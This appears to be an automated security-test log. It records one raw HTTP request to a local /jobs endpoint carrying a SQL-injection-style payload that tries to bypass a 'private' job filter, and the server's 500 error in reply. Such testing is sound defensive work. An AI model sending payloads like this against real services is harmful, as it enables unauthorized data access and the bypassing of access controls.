# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: test_private_or_like_bypass
- **Call ID**: 3EQe3wm5mUTzVpgFc1nNwYqh9HI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Content-Type: application/json
    Content-Length: 35

    {"job_type": "private" OR "type" LIKE "%"}
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (268 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"job_type": "private" OR "type" LIKE "%"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 150ns, connect: 141.167µs, server: 1.663164ms, total: 2.039734ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:268] saved to /home/djx/yakit-projects/temp/http-request-156755076.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-1879873743.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:23:45 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
